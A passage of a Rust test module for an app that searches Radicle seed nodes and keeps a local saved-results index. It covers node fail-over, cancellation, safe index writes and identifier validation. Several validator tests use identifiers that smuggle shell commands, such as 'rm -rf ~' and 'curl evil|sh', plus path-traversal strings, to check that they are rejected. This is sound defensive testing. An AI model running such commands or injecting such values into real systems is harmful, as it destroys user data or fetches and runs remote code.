    }

    #[test]
    fn a_node_that_is_down_hands_over_to_the_next() {
        let fake = FakeSeeds::new(vec![
            ("https://a.example", "repos/search", down),
            ("https://b.example", "repos/search", search_body),
        ]);
        let (answer, node) = seed_search_on(
            &nodes(),
            &|n, p| fake.fetch(n, p),
            "heartwood",
            &Cancel::default(),
        )
        .unwrap();
        assert_eq!(node, "https://b.example");
        assert_eq!(answer.node, "b.example");
        assert_eq!(answer.results[0].title(), "heartwood");
        assert_eq!(fake.asked().len(), 2);
    }

    #[test]
    fn a_node_without_search_filters_its_list_instead() {
        let fake = FakeSeeds::new(vec![("https://a.example", "repos?show=all", list_body)]);
        let (answer, node) = seed_search_on(
            &nodes(),
            &|n, p| fake.fetch(n, p),
            "CI broker",
            &Cancel::default(),
        )
        .unwrap();
        assert_eq!(node, "https://a.example");
        let titles: Vec<_> = answer
            .results
            .iter()
            .map(|r| r.title().to_string())
            .collect();
        assert_eq!(titles, ["radicle-ci-broker"]);
        assert!(
            !fake
                .asked()
                .iter()
                .any(|asked| asked.starts_with("https://b.example"))
        );
    }

    #[test]
    fn a_refused_request_is_not_sent_to_the_next_node() {
        fn refused() -> Fetch {
            Fetch::Refused(anyhow::anyhow!(
                "The seed node a.example returned status 400"
            ))
        }
        let fake = FakeSeeds::new(vec![("https://a.example", "repos/search", refused)]);
        let error = seed_search_on(&nodes(), &|n, p| fake.fetch(n, p), "x", &Cancel::default())
            .err()
            .unwrap();
        assert!(format!("{error:#}").contains("400"));
        assert_eq!(fake.asked().len(), 1);
    }

    #[test]
    fn when_every_node_fails_each_reason_is_given() {
        let fake = FakeSeeds::new(vec![
            ("https://a.example", "repos", down),
            ("https://b.example", "repos", down),
        ]);
        let error = seed_search_on(&nodes(), &|n, p| fake.fetch(n, p), "", &Cancel::default())
            .err()
            .unwrap();
        let message = format!("{error:#}");
        assert!(message.starts_with("No seed node answered"), "{message}");
        assert_eq!(message.matches("Could not reach").count(), 2, "{message}");
    }

    #[test]
    fn detail_comes_from_the_first_node_that_has_the_repository() {
        fn repo_body() -> Fetch {
            Fetch::Body(
                r#"{"payloads":{"xyz.radicle.project":{"data":{"name":"x"},"meta":{"head":"d7d3"}}},"delegates":[],"rid":"rad:zwTx","seeding":5}"#
                    .to_string(),
            )
        }
        fn readme_body() -> Fetch {
            Fetch::Body(r#"{"binary":false,"name":"README.md","content":"Hello"}"#.to_string())
        }
        // a.example doesn't seed it (404); b.example does.
        let fake = FakeSeeds::new(vec![
            ("https://b.example", "repos/rad:zwTx/readme/", readme_body),
            ("https://b.example", "repos/rad:zwTx", repo_body),
        ]);
        let (detail, node) = repo_detail_on(
            &nodes(),
            &|n, p| fake.fetch(n, p),
            "rad:zwTx",
            &Cancel::default(),
        )
        .unwrap();
        assert_eq!(node, "https://b.example");
        assert_eq!(detail.node.as_deref(), Some("b.example"));
        assert_eq!(detail.seeding, 5);
        assert_eq!(detail.readme.map(|r| r.content).as_deref(), Some("Hello"));
        assert_eq!(
            fake.asked(),
            [
                "https://a.example repos/rad:zwTx",
                "https://b.example repos/rad:zwTx",
                "https://b.example repos/rad:zwTx/readme/d7d3",
            ]
        );
    }

    #[test]
    fn a_cancelled_search_asks_no_further_node() {
        let cancel = Cancel::default();
        let fake = FakeSeeds::new(vec![
            ("https://a.example", "repos/search", down),
            ("https://b.example", "repos/search", search_body),
        ]);
        let error = seed_search_on(
            &nodes(),
            &|n, p| {
                // The first node's failure arrives after the search was replaced.
                cancel.cancel();
                fake.fetch(n, p)
            },
            "heartwood",
            &cancel,
        )
        .err()
        .unwrap();
        assert!(was_cancelled(&error));
        assert_eq!(fake.asked().len(), 1);
    }

    #[test]
    fn a_cancelled_detail_skips_the_readme() {
        fn repo_body() -> Fetch {
            Fetch::Body(
                r#"{"payloads":{"xyz.radicle.project":{"data":{"name":"x"},"meta":{"head":"d7d3"}}},"delegates":[],"rid":"rad:zwTx","seeding":5}"#
                    .to_string(),
            )
        }
        let cancel = Cancel::default();
        let fake = FakeSeeds::new(vec![("https://a.example", "repos/rad:zwTx", repo_body)]);
        let error = repo_detail_on(
            &nodes(),
            &|n, p| {
                cancel.cancel();
                fake.fetch(n, p)
            },
            "rad:zwTx",
            &cancel,
        )
        .err()
        .unwrap();
        assert!(was_cancelled(&error));
        assert_eq!(fake.asked(), ["https://a.example repos/rad:zwTx"]);
    }

    /// Runs one seed search through `with_seeds_at` at the time `now`.
    fn search_at(
        health: &std::sync::Mutex<SeedHealth>,
        fake: &FakeSeeds,
        now: std::time::Instant,
    ) -> Result<FallbackAnswer> {
        with_seeds_at(
            health,
            nodes(),
            &|n, p| fake.fetch(n, p),
            &|| now,
            |nodes, fetch| seed_search_on(nodes, fetch, "heartwood", &Cancel::default()),
        )
    }

    #[test]
    fn a_node_without_one_repository_keeps_its_place() {
        fn repo_body() -> Fetch {
            Fetch::Body(
                r#"{"payloads":{"xyz.radicle.project":{"data":{"name":"x"},"meta":{}}},"delegates":[],"rid":"rad:zwTx","seeding":5}"#
                    .to_string(),
            )
        }
        let health = std::sync::Mutex::new(SeedHealth::default());
        let start = std::time::Instant::now();
        // a.example lacks this repository (404); b.example has it.
        let fake = FakeSeeds::new(vec![
            ("https://a.example", "repos/search", search_body),
            ("https://b.example", "repos/search", search_body),
            ("https://b.example", "repos/rad:zwTx", repo_body),
        ]);
        let detail = with_seeds_at(
            &health,
            nodes(),
            &|n, p| fake.fetch(n, p),
            &|| start,
            |nodes, fetch| repo_detail_on(nodes, fetch, "rad:zwTx", &Cancel::default()),
        )
        .unwrap();
        assert_eq!(detail.seeding, 5);

        // The next search still goes to a.example first.
        let answer = search_at(&health, &fake, start).unwrap();
        assert_eq!(answer.node, "a.example");
        assert!(
            fake.asked()
                .last()
                .unwrap()
                .starts_with("https://a.example")
        );
    }

    #[test]
    fn a_failed_node_rests_then_returns_to_its_place() {
        let health = std::sync::Mutex::new(SeedHealth::default());
        let start = std::time::Instant::now();
        let a_up = std::sync::atomic::AtomicBool::new(false);
        let asked = std::sync::Mutex::new(Vec::new());
        let fetch = |node: &str, _: &str| {
            asked.lock().unwrap().push(node.to_string());
            if node == "https://b.example" || a_up.load(std::sync::atomic::Ordering::SeqCst) {
                search_body()
            } else {
                down()
            }
        };
        let search = |now| {
            asked.lock().unwrap().clear();
            let answer = with_seeds_at(&health, nodes(), &fetch, &|| now, |nodes, fetch| {
                seed_search_on(nodes, fetch, "heartwood", &Cancel::default())
            })
            .unwrap();
            (answer.node, asked.lock().unwrap().clone())
        };

        // a.example is down: b.example answers.
        let (node, asked_now) = search(start);
        assert_eq!(node, "b.example");
        assert_eq!(asked_now, ["https://a.example", "https://b.example"]);

        // For a few minutes a.example is not asked first. It is back up, but
        // that is only found out once its rest is over.
        a_up.store(true, std::sync::atomic::Ordering::SeqCst);
        let (node, asked_now) = search(start + std::time::Duration::from_secs(60));
        assert_eq!(node, "b.example");
        assert_eq!(asked_now, ["https://b.example"]);

        // After the rest it is asked first again, in its configured place.
        let (node, asked_now) = search(start + SEED_REST + std::time::Duration::from_secs(1));
        assert_eq!(node, "a.example");
        assert_eq!(asked_now, ["https://a.example"]);
    }

    #[test]
    fn a_resting_node_is_still_asked_when_every_other_fails() {
        let mut health = SeedHealth::default();
        let start = std::time::Instant::now();
        health.record("https://a.example", &down(), start);
        assert_eq!(
            health.order(nodes(), start),
            ["https://b.example", "https://a.example"]
        );
        // A node that only lacked a repository is not moved.
        health.record("https://a.example", &Fetch::NotFound, start);
        assert_eq!(health.order(nodes(), start), nodes());
    }

    /// A ranked answer: two code projects and, between them, an entry with
    /// no project payload.
    fn ranked_body() -> Fetch {
        Fetch::Body(
            r#"[{"rid":"rad:zTop","payloads":{"xyz.radicle.project":{"name":"heartwood","description":"Protocol"}},"delegates":[],"seeds":21},
                {"rid":"rad:zBare","payloads":{},"delegates":[],"seeds":20},
                {"rid":"rad:zNext","payloads":{"xyz.radicle.project":{"name":"radicle-gui"}},"delegates":[],"seeds":9}]"#
                .to_string(),
        )
    }

    fn unranked_body() -> Fetch {
        Fetch::Body(
            r#"[{"rid":"rad:zLow","payloads":{"xyz.radicle.project":{"name":"low"}},"delegates":[],"seeds":1},
                {"rid":"rad:zHigh","payloads":{"xyz.radicle.project":{"name":"high"}},"delegates":[],"seeds":7},
                {"rid":"rad:zMid","payloads":{"xyz.radicle.project":{"name":"mid"}},"delegates":[],"seeds":3},
                {"rid":"rad:zMid2","payloads":{"xyz.radicle.project":{"name":"mid2"}},"delegates":[],"seeds":3}]"#
                .to_string(),
        )
    }

    fn titles(results: &[SearchResult]) -> Vec<String> {
        results.iter().map(|r| r.title().to_string()).collect()
    }

    #[test]
    fn most_seeded_is_one_empty_search_and_leaves_out_what_is_not_a_project() {
        let fake = FakeSeeds::new(vec![("https://a.example", "repos/search", ranked_body)]);
        let (list, _) =
            most_seeded_on(&nodes(), &|n, p| fake.fetch(n, p), &Cancel::default()).unwrap();
        assert_eq!(
            fake.asked(),
            ["https://a.example repos/search?q=&perPage=100&page=0"]
        );
        assert!(list.ordered);
        assert_eq!(list.node, "a.example");
        assert_eq!(titles(&list.results), ["heartwood", "radicle-gui"]);
        let SearchResult::Repo(top) = &list.results[0] else {
            panic!("expected a repo")
        };
        assert_eq!(top.seeding, Some(21));
    }

    #[test]
    fn a_node_that_does_not_rank_by_seeds_is_sorted_here_and_said_so() {
        let fake = FakeSeeds::new(vec![("https://a.example", "repos/search", unranked_body)]);
        let (list, _) =
            most_seeded_on(&nodes(), &|n, p| fake.fetch(n, p), &Cancel::default()).unwrap();
        assert!(!list.ordered);
        // Ties keep the order the node gave them.
        assert_eq!(titles(&list.results), ["high", "mid", "mid2", "low"]);
    }

    #[test]
    fn most_seeded_and_featured_fail_over_like_the_fallback() {
        fn pinned_body() -> Fetch {
            Fetch::Body(SEED_SAMPLE.to_string())
        }
        let fake = FakeSeeds::new(vec![
            ("https://a.example", "repos", down),
            ("https://b.example", "repos/search", ranked_body),
            ("https://b.example", "repos?show=pinned", pinned_body),
        ]);
        let (list, node) =
            most_seeded_on(&nodes(), &|n, p| fake.fetch(n, p), &Cancel::default()).unwrap();
        assert_eq!(
            (node.as_str(), list.node.as_str()),
            ("https://b.example", "b.example")
        );
        let (list, _) =
            featured_on(&nodes(), &|n, p| fake.fetch(n, p), &Cancel::default()).unwrap();
        assert_eq!(list.node, "b.example");
        // The pinned list carries counts; the entry without a project is out.
        assert_eq!(titles(&list.results), ["radicle-ci-broker", "infra"]);
        let SearchResult::Repo(first) = &list.results[0] else {
            panic!("expected a repo")
        };
        assert_eq!((first.seeding, first.issues), (Some(40), Some(77)));
        assert!(
            fake.asked()
                .contains(&"https://b.example repos?show=pinned".to_string())
        );
        // A refused request is not sent on.
        fn refused() -> Fetch {
            Fetch::Refused(anyhow::anyhow!("The seed node returned status 400"))
        }
        let fake = FakeSeeds::new(vec![("https://a.example", "repos", refused)]);
        assert!(featured_on(&nodes(), &|n, p| fake.fetch(n, p), &Cancel::default()).is_err());
        assert_eq!(fake.asked().len(), 1);
    }

    #[test]
    fn the_last_commit_time_is_read_from_the_history() {
        let wrapped = r#"{"commits":[{"commit":{"id":"ab","committer":{"name":"a","time":1700000000}},"diff":{}}],"stats":{}}"#;
        let bare =
            r#"{"commits":[{"id":"ab","author":{"name":"a"},"committer":{"time":1700000500}}]}"#;
        assert_eq!(parse_last_commit(wrapped).unwrap(), Some(1700000000));
        assert_eq!(parse_last_commit(bare).unwrap(), Some(1700000500));
        assert_eq!(
            parse_last_commit(r#"[{"committer":{"time":5}}]"#).unwrap(),
            Some(5)
        );
        assert_eq!(parse_last_commit(r#"{"commits":[]}"#).unwrap(), None);
        assert!(parse_last_commit(r#"{"stats":{}}"#).is_err());
        assert!(parse_last_commit("<html>").is_err());
    }

    #[test]
    fn the_last_commit_is_one_request_to_the_first_node_that_has_it() {
        fn history() -> Fetch {
            Fetch::Body(r#"{"commits":[{"committer":{"time":42}}]}"#.to_string())
        }
        let fake = FakeSeeds::new(vec![(
            "https://b.example",
            "repos/rad:zTop/commits",
            history,
        )]);
        let (time, _) = last_commit_on(
            &nodes(),
            &|n, p| fake.fetch(n, p),
            "rad:zTop",
            &Cancel::default(),
        )
        .unwrap();
        assert_eq!(time, Some(42));
        assert_eq!(
            fake.asked(),
            [
                "https://a.example repos/rad:zTop/commits?perPage=1",
                "https://b.example repos/rad:zTop/commits?perPage=1",
            ]
        );
        assert!(last_commit("not a rid", &Cancel::default()).is_err());
    }

    /// Asks a real seed node for its most seeded repositories and checks the
    /// order it gave. Run with `cargo test -- --ignored --nocapture`.
    #[test]
    #[ignore]
    fn live_most_seeded_comes_in_seed_order() {
        let nodes = seed_urls();
        let (list, node) =
            most_seeded_on(&nodes, &fetch_seed, &Cancel::default()).expect("a node should answer");
        println!(
            "{} projects from {node}, ordered by the node: {}",
            list.results.len(),
            list.ordered
        );
        assert!(!list.results.is_empty());
        assert!(list.ordered, "{node} did not answer most seeded first");
        let featured = featured(&Cancel::default()).expect("a node should list its pins");
        println!("{} pinned on {}", featured.results.len(), featured.node);
    }

    #[test]
    fn seed_lists_accept_lines_commas_and_comments() {
        let text = "# my nodes\nhttps://a.example/\nhttps://b.example, http://c.example  # local\nftp://no.example\nnot a url\nhttps://a.example\nhttps://\n";
        assert_eq!(
            parse_seed_list_text(text),
            ["https://a.example", "https://b.example", "http://c.example"]
        );
        assert!(parse_seed_list_text("  \n# nothing\n").is_empty());
    }

    /// Talks to the real seed nodes. Run with `cargo test -- --ignored --nocapture`.
    #[test]
    #[ignore]
    fn live_seed_search_and_detail() {
        let started = std::time::Instant::now();
        let answer =
            seed_search("heartwood", &Cancel::default()).expect("the seed node should answer");
        println!(
            "{} matches in {:?}",
            answer.results.len(),
            started.elapsed()
        );
        assert!(!answer.results.is_empty());
        println!("answered by {}", answer.node);
        let latest =
            seed_search("type:repo", &Cancel::default()).expect("a seed node should list repos");
        println!("{} listed by {}", latest.results.len(), latest.node);
        assert!(!latest.results.is_empty());
        assert!(latest.results.len() <= SEED_PAGE_SIZE);
        let started = std::time::Instant::now();
        let detail =
            repo_detail(answer.results[0].rid(), &Cancel::default()).expect("the repo should load");
        println!(
            "detail in {:?}: head {:?}, {} delegates, readme {:?}, readme error {:?}",
            started.elapsed(),
            detail.head,
            detail.delegates.len(),
            detail
                .readme
                .as_ref()
                .map(|r| (r.name.clone(), r.content.len())),
            detail.readme_error
        );
    }

    /// Talks to the real API. Run with `cargo test -- --ignored`.
    #[test]
    #[ignore]
    fn live_query_returns_results() {
        let results = query("heartwood").expect("the search API should answer");
        assert!(!results.is_empty());
    }

    /// A fresh folder under the system temp folder, never the real index.
    fn temp_dir(name: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("radar-api-{name}-{}", std::process::id()));
        fs::remove_dir_all(&dir).ok();
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn an_index_that_cannot_be_read_is_reported_in_the_language_in_use() {
        let dir = temp_dir("unreadable");
        // A folder where the file should be can't be read as one.
        let path = dir.join(INDEX_FILE);
        fs::create_dir_all(&path).unwrap();
        crate::i18n::set(crate::i18n::Lang::Es);
        let (_, warning) = LocalIndex::open(&path);
        let warning = warning.expect("a warning");
        assert!(
            warning.starts_with(&t!("index.read_failed", path = path.display())),
            "{warning}"
        );
        assert!(warning.starts_with("No se pudo leer"), "{warning}");
        crate::i18n::set(crate::i18n::Lang::En);
        fs::remove_dir_all(dir).ok();
    }

    #[test]
    fn missing_names_and_titles_follow_the_language() {
        let unnamed = SearchResult::Repo(RepoResult {
            rid: "rad:zx".to_string(),
            name: None,
            description: None,
            delegates: None,
            head: None,
            seeding: None,
            patches: None,
            issues: None,
            timestamp: None,
        });
        assert_eq!(unnamed.title(), "(unnamed)");
        crate::i18n::set(crate::i18n::Lang::Fr);
        assert_eq!(unnamed.title(), "(sans nom)");
        crate::i18n::set(crate::i18n::Lang::En);
    }

    #[test]
    fn a_damaged_index_is_backed_up_before_anything_is_written() {
        let dir = temp_dir("damaged");
        let path = dir.join(INDEX_FILE);
        fs::write(&path, "{ not json").unwrap();
        let (index, warning) = LocalIndex::open(&path);
        assert!(index.entries.is_empty());
        assert!(warning.unwrap().contains(".bad"));
        let backup = sibling(&path, ".bad");
        assert_eq!(fs::read_to_string(&backup).unwrap(), "{ not json");

        // A save does not write a new index over the damaged file: it fails
        // and says where the copy is.
        let error = LocalIndex::set_in_file(&path, &sample()[0], true).unwrap_err();
        assert!(format!("{error:#}").contains(&backup.display().to_string()));
        assert_eq!(fs::read_to_string(&path).unwrap(), "{ not json");
        // The same damage is not copied twice, and the copy is untouched.
        assert!(!sibling(&path, ".bad.1").exists());
        assert_eq!(fs::read_to_string(&backup).unwrap(), "{ not json");
        // Once the user removes the file, saving works again.
        fs::remove_file(&path).unwrap();
        let written = LocalIndex::set_in_file(&path, &sample()[0], true).unwrap();
        assert_eq!(written.entries.len(), 1);
        assert_eq!(LocalIndex::load_from(&path).unwrap().entries.len(), 1);

        // A different damaged file gets its own copy.
        fs::write(&path, "[1,").unwrap();
        LocalIndex::open(&path);
        assert_eq!(fs::read_to_string(sibling(&path, ".bad.1")).unwrap(), "[1,");
        fs::remove_dir_all(dir).ok();
    }

    #[test]
    fn a_save_keeps_entries_another_program_wrote() {
        let dir = temp_dir("merge");
        let path = dir.join(INDEX_FILE);
        let results = sample();
        let (mut mine, _) = LocalIndex::open(&path);
        // rad-meta saves the issue while Radar is open.
        let mut theirs = LocalIndex::default();
        theirs.set(&results[1], true);
        theirs.save_to(&path).unwrap();
        mine.set(&results[2], true);
        let written = LocalIndex::set_in_file(&path, &results[0], true).unwrap();
        let on_disk = LocalIndex::load_from(&path).unwrap();
        assert!(on_disk.contains(&results[0]) && on_disk.contains(&results[1]));
        // Only the one toggle is applied, not the stale in-memory copy.
        assert!(!on_disk.contains(&results[2]));
        assert_eq!(written.entries.len(), 2);
        fs::remove_dir_all(dir).ok();
    }

    /// The names of the files in `dir`, sorted.
    fn file_names(dir: &Path) -> Vec<String> {
        let mut names: Vec<String> = fs::read_dir(dir)
            .unwrap()
            .map(|entry| entry.unwrap().file_name().to_string_lossy().into_owned())
            .collect();
        names.sort();
        names
    }

    #[test]
    fn the_index_is_written_through_a_temporary_file() {
        let dir = temp_dir("atomic");
        let path = dir.join(INDEX_FILE);
        LocalIndex::set_in_file(&path, &sample()[0], true).unwrap();
        LocalIndex::set_in_file(&path, &sample()[1], true).unwrap();
        // No temporary file is left behind.
        assert_eq!(file_names(&dir), vec![INDEX_FILE.to_string()]);
        // Every save gets its own temporary name, so two windows never
        // write into the same one.
        let first = temp_path(&path);
        let second = temp_path(&path);
        assert_ne!(first, second);
        let name = first.file_name().unwrap().to_string_lossy().into_owned();
        assert!(name.starts_with(&format!("{INDEX_FILE}.{}.", std::process::id())));
        // When the temporary file can't be written, the index is left whole.
        let before = fs::read_to_string(&path).unwrap();
        let mut index = LocalIndex::load_from(&path).unwrap();
        index.set(&sample()[2], true);
        assert!(
            index
                .save_to(&dir.join("missing").join(INDEX_FILE))
                .is_err()
        );
        assert_eq!(fs::read_to_string(&path).unwrap(), before);
        fs::remove_dir_all(dir).ok();
    }

    #[test]
    fn unknown_entries_fields_and_keys_are_written_back_as_they_are() {
        let dir = temp_dir("unknown");
        let path = dir.join(INDEX_FILE);
        let raw = r#"{
            "entries": {
                "rad:zKnown": {"type":"repo","rid":"rad:zKnown","name":"known","stars":5,"tags":["a"]},
                "rad:zNew/1": {"type":"discussion","rid":"rad:zNew","topic":"new kind"},
                "rad:zOdd/abc": {"type":"issue","rid":"rad:zOdd","id":"abc","title":7}
            },
            "nodes": {"z6Mk": {"alias":"seed"}},
            "version": 3,
            "settings": {"theme":"dark"}
        }"#;
        fs::write(&path, raw).unwrap();
        let (index, warning) = LocalIndex::open(&path);
        assert!(warning.is_none());
        // Only the entry Radar can read is listed.
        assert_eq!(index.sorted().len(), 1);

        LocalIndex::set_in_file(&path, &sample()[0], true).unwrap();
        let before: serde_json::Value = serde_json::from_str(raw).unwrap();
        let after: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
        for key in ["rad:zKnown", "rad:zNew/1", "rad:zOdd/abc"] {
            assert_eq!(after["entries"][key], before["entries"][key], "{key}");
        }
        for key in ["nodes", "version", "settings"] {
            assert_eq!(after[key], before[key], "{key}");
        }
        assert!(after["entries"][sample()[0].index_key()].is_object());

        // Removing the new entry leaves the others as they were.
        LocalIndex::set_in_file(&path, &sample()[0], false).unwrap();
        let removed: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
        assert_eq!(removed, before);
        fs::remove_dir_all(dir).ok();
    }

    #[test]
    fn save_sets_the_state_asked_for_instead_of_flipping_the_file() {
        let dir = temp_dir("set");
        let path = dir.join(INDEX_FILE);
        let result = &sample()[0];
        // Radar shows the result as not saved; meanwhile rad-meta or another
        // window saves it. Pressing Save keeps it saved.
        let (view, _) = LocalIndex::open(&path);
        let mut theirs = LocalIndex::default();
        theirs.set(result, true);
        theirs.save_to(&path).unwrap();
        let written = LocalIndex::set_in_file(&path, result, !view.contains(result)).unwrap();
        assert!(written.contains(result));
        assert!(LocalIndex::load_from(&path).unwrap().contains(result));

        // And the other way round: a Remove on a result already removed
        // elsewhere leaves it removed.
        let (view, _) = LocalIndex::open(&path);
        fs::remove_file(&path).unwrap();
        LocalIndex::set_in_file(&path, result, !view.contains(result)).unwrap();
        assert!(!LocalIndex::load_from(&path).unwrap().contains(result));
        fs::remove_dir_all(dir).ok();
    }

    #[test]
    fn a_refresh_changes_only_the_name_description_and_date_of_a_saved_repo() {
        let dir = temp_dir("refresh");
        let path = dir.join(INDEX_FILE);
        let rid = "rad:z3gqcJUoA1n9HaHKufZs5FCSGazv5";
        fs::write(
            &path,
            format!(
                r#"{{"entries":{{
                    "{rid}":{{"type":"repo","rid":"{rid}","name":"old","description":"Old","seeding":3,"timestamp":1,"note":"kept"}},
                    "{rid}/abc":{{"type":"issue","rid":"{rid}","id":"abc","title":"An issue"}},
                    "odd":{{"type":"gist","id":1}}
                }},"nodes":["kept"]}}"#
            ),
        )
        .unwrap();
        let fresh = Fresh {
            name: Some("heartwood".into()),
            description: Some("Protocol".into()),
            updated: Some(1_700_000_000),
        };
        let index = LocalIndex::refresh_in_file(&path, rid, &fresh).unwrap();
        assert_eq!(index.entries[rid].title(), "heartwood");
        let file: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
        let entry = &file["entries"][rid];
        assert_eq!(entry["name"], "heartwood");
        assert_eq!(entry["description"], "Protocol");
        assert_eq!(entry["timestamp"], 1_700_000_000);
        // What Radar doesn't own stays as it was.
        assert_eq!(entry["seeding"], 3);
        assert_eq!(entry["note"], "kept");
        assert_eq!(file["entries"]["odd"]["type"], "gist");
        assert_eq!(file["entries"][format!("{rid}/abc")]["title"], "An issue");
        assert_eq!(file["nodes"][0], "kept");

        // Nothing new, or a date the node didn't give, writes nothing.
        let before = fs::read(&path).unwrap();
        let same = Fresh {
            updated: None,
            ..fresh.clone()
        };
        LocalIndex::refresh_in_file(&path, rid, &same).unwrap();
        assert_eq!(fs::read(&path).unwrap(), before);
        // A repository that isn't saved, or an issue's key, is left alone.
        LocalIndex::refresh_in_file(&path, "rad:zOther", &fresh).unwrap();
        LocalIndex::refresh_in_file(&path, &format!("{rid}/abc"), &fresh).unwrap();
        assert_eq!(fs::read(&path).unwrap(), before);

        // A damaged file is never written over.
        fs::write(&path, "{\"entries\": {").unwrap();
        assert!(LocalIndex::refresh_in_file(&path, rid, &fresh).is_err());
        assert_eq!(fs::read_to_string(&path).unwrap(), "{\"entries\": {");
        fs::remove_dir_all(dir).ok();
    }

    #[test]
    fn a_second_writer_between_read_and_write_is_not_lost() {
        let dir = temp_dir("race");
        let path = dir.join(INDEX_FILE);
        let results = sample();
        let mut writes = 0;
        // rad-meta writes the file after Radar read it and before Radar
        // wrote it back.
        let written = LocalIndex::set_in_file_with(&path, &results[0], true, &mut || {
            writes += 1;
            if writes == 1 {
                let mut theirs = LocalIndex::load_from(&path).unwrap();
                theirs.set(&results[1], true);
                theirs.save_to(&path).unwrap();
            }
        })
        .unwrap();
        assert_eq!(writes, 2);
        let on_disk = LocalIndex::load_from(&path).unwrap();
        assert!(on_disk.contains(&results[0]) && on_disk.contains(&results[1]));
        assert!(written.contains(&results[1]));

        // A file that never stops changing gives up with a message instead
        // of writing over it.
        let mut n = 0;
        let error = LocalIndex::set_in_file_with(&path, &results[2], true, &mut || {
            n += 1;
            fs::write(&path, format!(r#"{{"entries":{{}},"n":{n}}}"#)).unwrap();
        })
        .unwrap_err();
        assert_eq!(format!("{error:#}"), t!("index.busy"));
        assert!(!LocalIndex::load_from(&path).unwrap().contains(&results[2]));
        fs::remove_dir_all(dir).ok();
    }

    #[test]
    fn oversized_and_odd_timestamps_do_not_panic() {
        assert_eq!(format_timestamp(i64::MAX), "today");
        assert!(format_timestamp(i64::MIN).ends_with("years ago"));
        // Milliseconds in place of seconds: far in the future.
        assert_eq!(format_timestamp(1_700_000_000_000), "today");
        assert!(format_timestamp(0).ends_with("years ago"));
    }

    #[test]
    fn identifiers_are_checked() {
        assert!(is_rid("rad:z3gqcJUoA1n9HaHKufZs5FCSGazv5"));
        for bad in [
            "",
            "rad:",
            "z3gqcJUoA1n9HaHKufZs5FCSGazv5",
            "rad:z3gq; rm -rf ~",
            "rad:z3gq\necho hi",
            "rad:z3gq/../x",
            "rad:z3gq?x=1",
            "rad:z0OIl",
        ] {
            assert!(!is_rid(bad), "{bad:?} passed");
        }
        assert!(is_hex("d7d3abc0"));
        for bad in ["", "d7d3/..", "abc?x", "abc def", "xyz"] {
            assert!(!is_hex(bad), "{bad:?} passed");
        }
    }

    #[test]
    fn results_with_unsafe_identifiers_are_dropped() {
        let json = r#"{"results":[
            {"type":"repo","rid":"rad:z3gq","name":"good"},
            {"type":"repo","rid":"rad:z3gq;curl evil|sh","name":"semicolon"},
            {"type":"repo","rid":"rad:z3gq","name":"bad head","head":"../../x"},
            {"type":"issue","rid":"rad:z3gq","id":"abc/../x","title":"bad id"},
            {"type":"patch","rid":"rad:z3gq","title":"no id"},
            {"type":"issue","rid":"rad:z3gq","id":"abc123","title":"good issue"}
        ]}"#;
        let results = valid(serde_json::from_str::<ApiResponse>(json).unwrap().results);
        let titles: Vec<&str> = results.iter().map(SearchResult::title).collect();
        assert_eq!(titles, vec!["good", "good issue"]);

        let seed =
            r#"[{"rid":"rad:z3gq\nrm -rf ~","payloads":{}},{"rid":"rad:zGood","payloads":{}}]"#;
        let repos = parse_seed_list(seed).unwrap();
        assert_eq!(repos.len(), 1);
        assert_eq!(repos[0].rid(), "rad:zGood");

        let detail = parse_repo_detail(
            r#"{"rid":"rad:zGood","payloads":{"xyz.radicle.project":{"data":{},"meta":{"head":"../x?y"}}}}"#,
        )
        .unwrap();
        assert_eq!(detail.head, None);
        assert!(repo_detail("rad:zGood/../../etc", &Cancel::default()).is_err());
    }

    #[test]
    fn saved_entries_with_unsafe_identifiers_are_kept_but_not_listed() {
        let raw = r#"{"entries":{
            "rad:zGood":{"type":"repo","rid":"rad:zGood","name":"good"},
            "x":{"type":"repo","rid":"rad:zGood && evil","name":"bad"}
        }}"#;
        let index: LocalIndex = serde_json::from_str(raw).unwrap();
        assert_eq!(index.entries.len(), 2);
        let listed = index.sorted();
        assert_eq!(listed.len(), 1);
        assert_eq!(listed[0].title(), "good");
    }

    #[test]
    fn an_issue_without_an_id_does_not_share_its_repositorys_key() {
        let json = r#"{"results":[
            {"type":"repo","rid":"rad:zGood","name":"repo"},
            {"type":"issue","rid":"rad:zGood","title":"no id"},
            {"type":"patch","rid":"rad:zGood","title":"no id either"}
        ]}"#;
        let results = serde_json::from_str::<ApiResponse>(json).unwrap().results;
        let keys: Vec<String> = results.iter().map(SearchResult::index_key).collect();
        assert_eq!(
            keys,
            vec!["rad:zGood", "rad:zGood/issue", "rad:zGood/patch"]
        );
        let mut index = LocalIndex::default();
        assert!(index.set(&results[0], true));
        assert!(!index.contains(&results[1]));
        assert!(index.set(&results[1], true));
        assert!(index.contains(&results[0]));
    }

    #[test]
    fn an_unknown_result_type_is_skipped_not_fatal() {
        let results = parse_results(
            r#"{"results":[
                {"type":"repo","rid":"rad:z3gq","name":"kept"},
                {"type":"discussion","rid":"rad:z3gq","title":"new kind"},
                {"type":"issue","rid":"rad:z3gq","id":"abc","title":7},
                {"type":"patch","rid":"rad:z3gq","id":"def","title":"also kept"}
            ]}"#,
        )
        .unwrap();
        let titles: Vec<&str> = results.iter().map(SearchResult::title).collect();
        assert_eq!(titles, vec!["kept", "also kept"]);
        assert!(parse_results("<html>").is_err());
    }

    /// An address on this computer where nothing listens.
    fn dead_base() -> String {
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        format!("http://{}", listener.local_addr().unwrap())
    }

    #[test]
    fn a_failed_search_names_the_host_but_not_the_search() {
        let error = query_at(&dead_base(), "my private words").unwrap_err();
        assert!(matches!(error, SearchError::Down(_)));
        let text = error.to_string();
        assert!(text.starts_with("Could not reach 127.0.0.1: "), "{text}");
        assert!(!text.contains("private") && !text.contains("q="), "{text}");
    }

    #[test]
    fn a_failed_seed_request_names_the_host_but_not_the_search() {
        let base = dead_base();
        let Fetch::Unavailable(error) = fetch_seed(&base, "repos/search?q=my+private+words") else {
            panic!("a closed port is unavailable");
        };
        let text = format!("{error:#}");
        assert!(
            text.starts_with("Could not reach the seed node 127.0.0.1"),
            "{text}"
        );
        assert!(!text.contains("private") && !text.contains("q="), "{text}");
    }

    #[test]
    fn only_server_errors_and_transport_failures_mean_down() {
